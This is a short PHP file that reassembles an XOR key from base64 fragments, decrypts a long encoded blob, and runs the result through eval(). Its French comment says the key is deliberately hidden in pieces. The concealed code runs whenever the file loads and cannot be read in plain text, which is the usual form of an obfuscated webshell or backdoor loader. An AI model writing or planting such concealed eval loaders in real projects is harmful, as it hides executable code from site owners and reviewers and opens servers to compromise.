<?php
// Reconstruction de la clé (clé cachée en morceaux)
$key_parts = array(
    "cTNpdQ==",
    "cmdocQ==",
    "MDlyZw==",
    "OGhxYQ==",
    "cDlyZw==",
    "aHBxYQ==",
    "ZXI1Zw==",
    "aXBlYQ==",
    "b3FpaA==",
    "amdxMw==",
    "LTk0Zw==",
    "aDg=",
);

$key = '';
foreach ($key_parts as $p) {
    $key .= base64_decode($p);
}

function xor_decrypt($data, $key) {
    $out = '';
    $key_len = strlen($key);
    for ($i=0; $i < strlen($data); $i++) {
        $out .= chr(ord($data[$i]) ^ ord($key[$i % $key_len]));
    }
    return $out;
}

$encoded_data = 'TQwZHQJHYgNVSAcOSg0uDh5aF0dPEx4PAxtSSBkRCwQDXxkAGkBKOV9cRRIBShRsBhsRAkhTXVYWAlRHEBEAFwIPGFJKa294XAFBUEE+KDQ9M00QEFpZUFoAT2VRDlRVQ0dBUUszUkcYSFUTFUoCCAYDFEFYUkcCGgAKDxwUQUFRbVETDRldAUAYVUEMBgIIBgJVGU9aBUhWEh1KVUdBUAprRVIVR0lQRUEKEgEHSkACXl4eD21IGFETSVVSRw0JWU1aTgNIe0FQGVIaSFAUDRYXFQ4PWEVFHRQaGAUJAlYNBAlaSB8TUg0GHxRPURkZCW0YSFFBUBlSR0wvIiQ2IXwoJytCJD0jJjo5QCxoCkpZFE9lUQ5JVzsJHhBcUBZHayUiT1ICeEdIUFFBRVIVAgoYCkFIAgQbTVx7Ew0ZFEdIGFFWERwGT0FKOhlSRxgVUQQcShdHARZZQUEAUBQZHwsSClFUVVdHVlxZSRNHQRgKOUlVUkdIURAZFwRQB1FGH00CQFN6UUFFUhVHSVAAGQYFQUFRbVETDRlJbUgYURMMGQECSBhWEVJDSg0CER9XAQJITUxcRVVXBg0fERFIUUBIEW1REw0ZFEdIGFVsOjAhNCE+fmJVImo6PjMjHi88Tx8FEUIvFVpJUiwPGRAFAQ5HPmd9FxZcYhhRE0lVUkdIFFNRHUcfBwURVwJ4R0hQUUFFUhUCERkRSUZKY0hKR1FOJxkUR0hdHUAMVRsBQFEUSxcUSAcfEhUZT1pVUFYCChxTDhsdQkFGURJiSkdREw0ZFEcNWxlcSVIRCAYXWUsfQANiUUFQGVJHSFAUGQwGHU5SekVBT1EUYkpHURNIQV0TQBFKORQ=';

$decoded = xor_decrypt(base64_decode($encoded_data), $key);
eval("?>" . $decoded);
?>